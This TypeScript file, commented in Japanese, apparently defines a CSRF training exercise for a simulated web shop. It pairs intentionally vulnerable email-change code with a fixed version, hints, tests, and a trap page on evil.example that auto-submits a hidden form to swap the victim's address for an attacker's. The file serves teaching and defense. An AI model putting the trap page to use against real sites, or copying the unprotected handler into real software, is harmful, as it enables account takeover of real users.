// CSRF（クロスサイトリクエストフォージェリ）の演習。会員設定のメールアドレス変更を、別のサイトのページから送らせる。

import type { LabDriver, LabState, Scenario } from "../engine/types";
import {
  ALICE_PASSWORD,
  BOB_PASSWORD,
  commonCode,
  EVIL,
  LOGOUT_CODE,
  SHOP,
  USERS,
  attackerSite,
  fail,
  login,
  parseForms,
  pass,
  post,
} from "./shared";

const ALICE_EMAIL = "alice@mail.example";
const ATTACKER_EMAIL = "attacker@evil.example";
const SETTINGS = `${SHOP}/settings`;
const EMAIL_ACTION = `${SHOP}/settings/email`;

const BASE = `${commonCode("/settings")}
// 外部の決済サービスから会員をPOSTで戻すために、セッションCookieをSameSite=Noneで発行している。
// そのため、別のサイトから送られたPOSTにもCookieが付く（ブラウザの既定のLaxには頼れない）
app.session({ sameSite: 'None', secure: true });

app.get('/', (req, res) => {
  const user = currentUser(req);
  res.send(page('ツバメ文具店', '<p>文具の通販サイトです。<a href="/settings">会員設定</a></p>', user));
});

function loginForm(error) {
  return (error ? '<p class="error">' + escapeHtml(error) + '</p>' : '')
    + '<form method="post" action="/login">'
    + '<label>会員名 <input name="name" autocomplete="off"></label>'
    + '<label>パスワード <input name="password" type="password"></label>'
    + '<button>ログイン</button></form>';
}

app.get('/login', (req, res) => {
  res.send(page('ログイン', loginForm(''), null));
});

app.post('/login', (req, res) => {
  const rows = db.query(
    'SELECT id FROM users WHERE name = ? AND password = ?',
    [req.body.name || '', req.body.password || '']
  );
  if (rows.length === 0) {
    return res.status(401).send(page('ログイン', loginForm('会員名かパスワードが違います'), null));
  }
  req.session.regenerate();
  req.session.userId = rows[0].id;
  res.redirect('/settings');
});

// 会員設定の画面。hiddenには、フォームに足す隠し項目のHTMLを渡す
function settingsPage(user, hidden, message) {
  return page('会員設定',
    (message ? '<p class="notice">' + escapeHtml(message) + '</p>' : '')
    + '<p>現在のメールアドレス: ' + escapeHtml(user.email) + '</p>'
    + '<form method="post" action="/settings/email">'
    + hidden
    + '<label>新しいメールアドレス <input name="email" type="email" autocomplete="off"></label>'
    + '<button>変更する</button></form>', user);
}

// hiddenには、入力エラーで再表示するフォームに足す隠し項目のHTMLを渡す
function updateEmail(req, res, user, hidden) {
  const email = String(req.body.email || '').trim();
  if (!/^[^@\\s]+@[^@\\s]+$/.test(email)) {
    return res.status(400).send(settingsPage(user, hidden || '', 'メールアドレスの形式が正しくありません'));
  }
  db.query('UPDATE users SET email = ? WHERE id = ?', [email, user.id]);
  log('メールアドレスを変更: ' + user.name + ' → ' + email);
  res.redirect('/settings?updated=1');
}
${LOGOUT_CODE}`;

const VULNERABLE = `// メールアドレスの変更。ログイン中（Cookieが付いている）なら、届いた値でそのまま更新する
app.get('/settings', (req, res) => {
  const user = currentUser(req);
  if (!user) return res.redirect('/login');
  res.send(settingsPage(user, '', req.query.updated ? '変更しました' : ''));
});

app.post('/settings/email', (req, res) => {
  const user = currentUser(req);
  if (!user) return res.redirect('/login');
  updateEmail(req, res, user);
});
`;

const SOLUTION = `// 状態を変えるリクエストは、送信元のサイトを確かめ、セッションに結び付いたトークンを照合する
app.use((req, res, next) => {
  if (req.method === 'GET' || req.method === 'HEAD') return next();
  const site = req.get('sec-fetch-site');
  if (site) {
    // Fetch Metadataを送るブラウザ: 自サイトからの送信と、利用者の直接操作だけを通す
    if (site !== 'same-origin' && site !== 'none') {
      return res.status(403).send(page('送信できません', '<p>別のサイトからの送信は受け付けていません。</p>', null));
    }
  } else {
    // Sec-Fetch-Siteを送らないブラウザ: Originが付いていれば自サイトかを確かめる
    const origin = req.get('origin');
    if (origin && origin !== 'https://shop.example') {
      return res.status(403).send(page('送信できません', '<p>別のサイトからの送信は受け付けていません。</p>', null));
    }
  }
  next();
});

app.get('/settings', (req, res) => {
  const user = currentUser(req);
  if (!user) return res.redirect('/login');
  if (!req.session.csrfToken) req.session.csrfToken = crypto.randomId(32);
  const hidden = '<input type="hidden" name="csrf_token" value="' + escapeHtml(req.session.csrfToken) + '">';
  res.send(settingsPage(user, hidden, req.query.updated ? '変更しました' : ''));
});

app.post('/settings/email', (req, res) => {
  const user = currentUser(req);
  if (!user) return res.redirect('/login');
  const expected = req.session.csrfToken;
  const sent = typeof req.body.csrf_token === 'string' ? req.body.csrf_token : '';
  if (!expected || !sent || !crypto.timingSafeEqual(sent, expected)) {
    return res.status(403).send(settingsPage(user, '', 'フォームの有効期限が切れました。設定画面を開き直してください'));
  }
  // 照合を通った要求なので、入力エラーの再表示フォームにもトークンを入れる
  const hidden = '<input type="hidden" name="csrf_token" value="' + escapeHtml(expected) + '">';
  updateEmail(req, res, user, hidden);
});
`;

const TRAP_INITIAL = `<!doctype html>
<html lang="ja">
<head><meta charset="utf-8"><title>抽選のお知らせ</title></head>
<body>
<h1>抽選に当選しました</h1>
<p>景品の受け取り手続きをしています。しばらくお待ちください。</p>

<!-- actionには、ツバメ文具店の会員設定のフォームの送信先を入れる -->
<form id="f" method="post" action="">
  <input type="hidden" name="email" value="${ATTACKER_EMAIL}">
</form>

<!-- 実際のブラウザでは、このスクリプトがページを開いた直後にフォームを送る -->
<script>document.getElementById('f').submit();</script>
</body>
</html>`;

const TRAP_COMPLETE = TRAP_INITIAL.replace(
  'action=""',
  `action="${EMAIL_ACTION}"`,
);

function emailOf(state: LabState, id: number): string | undefined {
  const row = state.sites[SHOP]?.db.users?.rows.find((r) => r.id === id);
  return typeof row?.email === "string" ? row.email : undefined;
}

function aliceEmail(state: LabState): string | undefined {
  return emailOf(state, 2);
}

/**
 * 被害者が罠ページを開く。この模擬環境ではページ内のスクリプトを動かさないので、
 * 最初のフォームを被害者のブラウザから送り、「開くと自動で送信される」動作を再現する
 */
async function openTrap(lab: LabDriver, html: string): Promise<void> {
  await lab.setTrapPage("/", html);
  const opened = await lab.navigate("victim", {
    url: `${EVIL}/`,
    initiator: null,
  });
  const form = parseForms(opened.response.body, `${EVIL}/`)[0];
  if (!form) return;
  if (form.method === "GET") {
    const url = new URL(form.action);
    for (const [key, value] of Object.entries(form.fields)) {
      url.searchParams.set(key, value);
    }
    await lab.navigate("victim", { url: url.href, initiator: `${EVIL}/` });
    return;
  }
  await post(lab, "victim", form.action, form.fields, `${EVIL}/`);
}

/** その役のブラウザで会員設定を開き、メールアドレス変更のフォームが送る値（隠し項目を含む）を読む */
async function settingsFields(
  lab: LabDriver,
  actor: "attacker" | "victim",
): Promise<Record<string, string>> {
  const result = await lab.navigate(actor, {
    url: SETTINGS,
    initiator: `${SHOP}/`,
  });
  const form = parseForms(result.response.body, result.url).find(
    (f) => f.action === EMAIL_ACTION,
  );
  return { ...(form?.fields ?? {}) };
}

function unchanged(state: LabState): boolean {
  return aliceEmail(state) === ALICE_EMAIL;
}

export const csrf: Scenario = {
  id: "csrf",
  title: "別のサイトから設定を変えさせる",
  summary:
    "ツバメ文具店の会員設定で、メールアドレスを変更できる。外部の決済サービスと連携するため、セッションCookieをSameSite=Noneで発行していて、別のサイトから送られたPOSTにもCookieが付く。",
  sites: [
    {
      origin: SHOP,
      ip: "203.0.113.10",
      label: "ツバメ文具店",
      code: BASE,
      db: { users: USERS },
    },
    attackerSite(),
  ],
  target: SHOP,
  vulnerableCode: VULNERABLE,
  solutionCode: SOLUTION,
  solutionNotes: [
    "セッションごとに推測できないトークンを作ってセッションに保存し、フォームのhiddenに入れる。POSTを受けたら、届いた値とセッションの値をtimingSafeEqualで照合する。トークンが無い、空、別のセッションのものなら断る",
    "Sec-Fetch-Siteがcross-siteやsame-siteの状態変更リクエストは断る（Fetch Metadata）。Sec-Fetch-Siteを送らないブラウザでは、Originヘッダが自サイトかを確かめる",
    "SameSiteは多層防御として使う。外部連携でNoneが要るのは戻り先の一部だけのことが多い。会員のセッションCookieはLaxに戻し、連携には別のCookieや一度きりの値を使う",
    "状態を変える操作にGETを使わない。GETはリンクや画像の読み込みでも送られ、SameSite=Laxでもトップレベルの遷移ならCookieが付く",
    "同じサイトにXSSがあると、スクリプトがフォームからトークンを読んで送れるので、CSRFの対策は破られる。XSSの対策と組み合わせる",
  ],
  actors: ["attacker", "victim"],
  startUrl: { attacker: SETTINGS, victim: SETTINGS },
  setup: async (lab) => {
    await login(lab, "victim", "alice", ALICE_PASSWORD);
    // 攻撃者も自分の会員アカウント（bob）を持っていて、フォームの形を調べられる
    await login(lab, "attacker", "bob", BOB_PASSWORD);
  },
  examples: [
    {
      label: "正規の変更",
      field: "email",
      value: "bob@mail.example",
      note: "会員設定の画面から送る。「通信」でOriginとSec-Fetch-Siteがsame-originになっていることを見る",
    },
    {
      label: "送信先を調べる",
      field: "email",
      value: "bob+check@mail.example",
      note: "フォームの送信先（POST /settings/email）と、送られる項目がemailだけであることを確かめる",
    },
    {
      label: "罠ページで使う値",
      field: "email",
      value: "bob+trap@mail.example",
      note: "「被害者が罠ページを開く」のHTMLで、actionに送信先を入れ、hiddenのemailをこの値にして開かせる。https://evil.example/ はそのとき配られる。Sec-Fetch-Siteがcross-siteでもCookieが付き、変更が通る",
    },
    {
      label: "攻撃者の宛先",
      field: "email",
      value: ATTACKER_EMAIL,
      note: "被害者に罠ページを開かせたとき、被害者のメールアドレスがこの値に置き換わる",
    },
  ],
  missions: [
    {
      id: "change-email",
      phase: "attack",
      title: "被害者のメールアドレスを書き換える",
      detail: `被害者（alice）が罠ページを開いただけで、aliceのメールアドレスが ${ATTACKER_EMAIL} のような攻撃者のアドレスに変われば達成`,
      hints: [
        "自分（bob）の会員設定を開き、メールアドレスを変更してみる。「通信」で、どこに何が送られたかを見る",
        "送られるのはCookieとemailだけ。サーバーは「Cookieが付いていれば本人の操作」とみなしている",
        '罠ページのフォームのactionに、会員設定のフォームと同じ送信先を入れる。method="post"とemailの項目はそのまま使える',
        "「被害者が罠ページを開く」を押し、被害者の通信でCookieが付いたか、Sec-Fetch-Siteが何になっているかを見る",
      ],
      check: (state) => aliceEmail(state)?.endsWith("@evil.example") === true,
    },
    {
      id: "fix",
      phase: "defend",
      title: "別のサイトから送られた変更を受け付けないように直す",
      detail:
        "攻撃のテストがすべて止まり、会員設定からの正規の変更が通れば達成",
      hints: [
        "攻撃者のページが知りえない値を、フォームの隠し項目に入れて照合する。値はセッションに保存する",
        "crypto.randomId() で推測できない値を作り、照合にはcrypto.timingSafeEqual() を使う。値が無いときや空のときは断る",
        "トークンに加えて、req.get('sec-fetch-site') がcross-siteの状態変更リクエストを断る。このヘッダが無いときはreq.get('origin') を確かめる",
      ],
    },
  ],
  victimActions: [
    {
      id: "open-trap",
      label: "被害者が罠ページを開く",
      detail:
        "ログイン中の被害者が、メールで届いたリンクから https://evil.example/ を開く。ここではスクリプトを動かさない代わりに、ページの最初のフォームを被害者のブラウザから送り、開くと自動で送信される動作を再現する",
      input: {
        label: "罠ページのHTML（https://evil.example/ で配られる）",
        initial: TRAP_INITIAL,
        multiline: true,
      },
      run: async (lab, input) => {
        await openTrap(lab, input);
      },
    },
  ],
  tests: [
    {
      id: "trap-page",
      kind: "attack",
      label: "罠ページを開いても、メールアドレスが変わらない",
      run: async (lab) => {
        await openTrap(lab, TRAP_COMPLETE);
        const state = await lab.state();
        return unchanged(state)
          ? pass(
              "evil.exampleのページからemailだけを送ったが、aliceのメールアドレスは変わらなかった",
            )
          : fail(
              `evil.exampleのページから送ったemailで、aliceのメールアドレスが ${aliceEmail(state)} に変わった`,
            );
      },
    },
    {
      id: "no-token",
      kind: "attack",
      label: "トークンの無い送信を受け付けない",
      run: async (lab) => {
        // トークンの照合だけを確かめるため、shop.exampleの画面から送った形にする
        await post(
          lab,
          "victim",
          EMAIL_ACTION,
          { email: ATTACKER_EMAIL },
          SETTINGS,
        );
        const state = await lab.state();
        return unchanged(state)
          ? pass("emailだけを送ったが、変更は断られた")
          : fail(
              "トークンを付けずにemailだけを送ると、変更が通る（自サイトの画面から送った形で確かめた）",
            );
      },
    },
    {
      id: "empty-token",
      kind: "attack",
      label: "空のトークンを受け付けない",
      run: async (lab) => {
        const fields = await settingsFields(lab, "victim");
        const body: Record<string, string> = {};
        for (const name of Object.keys(fields)) body[name] = "";
        body.email = ATTACKER_EMAIL;
        await post(lab, "victim", EMAIL_ACTION, body, SETTINGS);
        const state = await lab.state();
        return unchanged(state)
          ? pass("隠し項目を空にして送ったが、変更は断られた")
          : fail(
              "フォームの隠し項目を空にして送ると、変更が通る。トークンが空のときも断る",
            );
      },
    },
    {
      id: "other-token",
      kind: "attack",
      label: "別のセッションのトークンを受け付けない",
      run: async (lab) => {
        // 攻撃者が自分のアカウント（bob）で手に入れたトークンを、被害者に送らせる
        const bobFields = await settingsFields(lab, "attacker");
        await settingsFields(lab, "victim");
        await post(
          lab,
          "victim",
          EMAIL_ACTION,
          { ...bobFields, email: ATTACKER_EMAIL },
          SETTINGS,
        );
        const state = await lab.state();
        return unchanged(state)
          ? pass(
              "bobのセッションのトークンを付けて送ったが、aliceの変更は断られた",
            )
          : fail(
              "bobのセッションで発行されたトークンを付けると、aliceのメールアドレスが変わる。トークンは発行したセッションと照合する",
            );
      },
    },
    {
      id: "cross-site",
      kind: "attack",
      label: "Sec-Fetch-Site: cross-siteの変更を断る",
      run: async (lab) => {
        // 正しいトークンが付いていても、別のサイトから来た状態変更は断る
        const fields = await settingsFields(lab, "victim");
        const result = await post(
          lab,
          "victim",
          EMAIL_ACTION,
          { ...fields, email: ATTACKER_EMAIL },
          `${EVIL}/`,
        );
        const state = await lab.state();
        const sent =
          result.entries[0]?.request.headers["sec-fetch-site"] ?? "（なし）";
        return unchanged(state)
          ? pass(
              `Sec-Fetch-Site: ${sent} の送信は、正しいトークンが付いていても断られた`,
            )
          : fail(
              `Sec-Fetch-Site: ${sent} の送信で、メールアドレスが変わった。トークンが漏れた場合に備えて、送信元のサイトも確かめる`,
            );
      },
    },
    {
      id: "origin-fallback",
      kind: "attack",
      label: "Sec-Fetch-Siteが無いときは、Originで別のサイトを断る",
      run: async (lab) => {
        // Fetch Metadataを送らない古いブラウザを想定し、ヘッダを手で組み立てて送る
        const fields = await settingsFields(lab, "victim");
        const sid = (await lab.state()).actors.victim.cookies.find(
          (c) => c.name === "sid" && c.domain === "shop.example",
        );
        const response = await lab.raw({
          method: "POST",
          url: EMAIL_ACTION,
          headers: {
            cookie: `sid=${sid?.value ?? ""}`,
            origin: EVIL,
            "content-type": "application/x-www-form-urlencoded",
          },
          body: new URLSearchParams({
            ...fields,
            email: ATTACKER_EMAIL,
          }).toString(),
        });
        const state = await lab.state();
        return unchanged(state)
          ? pass(
              `Sec-Fetch-Siteが無く Origin: ${EVIL} の送信は断られた（ステータス ${response.status}）`,
            )
          : fail(
              `Sec-Fetch-Siteが無く Origin: ${EVIL} の送信で、メールアドレスが変わった。ヘッダが無いときはOriginを確かめる`,
            );
      },
    },
    {
      id: "legit-change",
      kind: "legit",
      label: "自分の会員設定から送ると、メールアドレスが変わる",
      run: async (lab) => {
        const fields = await settingsFields(lab, "victim");
        const next = "alice.new@mail.example";
        const result = await post(
          lab,
          "victim",
          EMAIL_ACTION,
          { ...fields, email: next },
          SETTINGS,
        );
        const state = await lab.state();
        return aliceEmail(state) === next
          ? pass(`会員設定のフォームから ${next} を送ると、変更が通った`)
          : fail(
              `会員設定のフォームから ${next} を送っても変わらない（ステータス ${result.response.status}）。正規の画面から送った値は通す`,
            );
      },
    },
    {
      id: "legit-retry",
      kind: "legit",
      label: "入力エラーの後、再表示されたフォームから送り直せる",
      run: async (lab) => {
        const fields = await settingsFields(lab, "victim");
        const rejected = await post(
          lab,
          "victim",
          EMAIL_ACTION,
          { ...fields, email: "" },
          SETTINGS,
        );
        const form = parseForms(rejected.response.body, rejected.url).find(
          (f) => f.action === EMAIL_ACTION,
        );
        const next = "alice.retry@mail.example";
        await post(
          lab,
          "victim",
          EMAIL_ACTION,
          { ...(form?.fields ?? {}), email: next },
          SETTINGS,
        );
        const state = await lab.state();
        return aliceEmail(state) === next
          ? pass(
              `空欄で送って断られた後、再表示されたフォームから ${next} を送ると変更が通った`,
            )
          : fail(
              `入力エラーで再表示されたフォームから送り直すと断られた（ステータス ${rejected.response.status} の後）。再表示のフォームにもトークンを入れる`,
            );
      },
    },
    {
      id: "legit-origin",
      kind: "legit",
      label: "Sec-Fetch-Siteが無くても、Originが自サイトなら通る",
      run: async (lab) => {
        const fields = await settingsFields(lab, "victim");
        const sid = (await lab.state()).actors.victim.cookies.find(
          (c) => c.name === "sid" && c.domain === "shop.example",
        );
        const next = "alice.old-browser@mail.example";
        const response = await lab.raw({
          method: "POST",
          url: EMAIL_ACTION,
          headers: {
            cookie: `sid=${sid?.value ?? ""}`,
            origin: SHOP,
            "content-type": "application/x-www-form-urlencoded",
          },
          body: new URLSearchParams({ ...fields, email: next }).toString(),
        });
        const state = await lab.state();
        return aliceEmail(state) === next
          ? pass(
              `Fetch Metadataを送らないブラウザから Origin: ${SHOP} で送ると、変更が通った`,
            )
          : fail(
              `Sec-Fetch-Siteが無く Origin: ${SHOP} の送信が断られた（ステータス ${response.status}）。ヘッダが無いだけで断ると、古いブラウザの会員が変更できない`,
            );
      },
    },
  ],
  exploit: async (lab) => {
    // 自分のアカウントでフォームの送信先と項目を調べ、罠ページに写して被害者に開かせる
    await settingsFields(lab, "attacker");
    await openTrap(lab, TRAP_COMPLETE);
  },
};
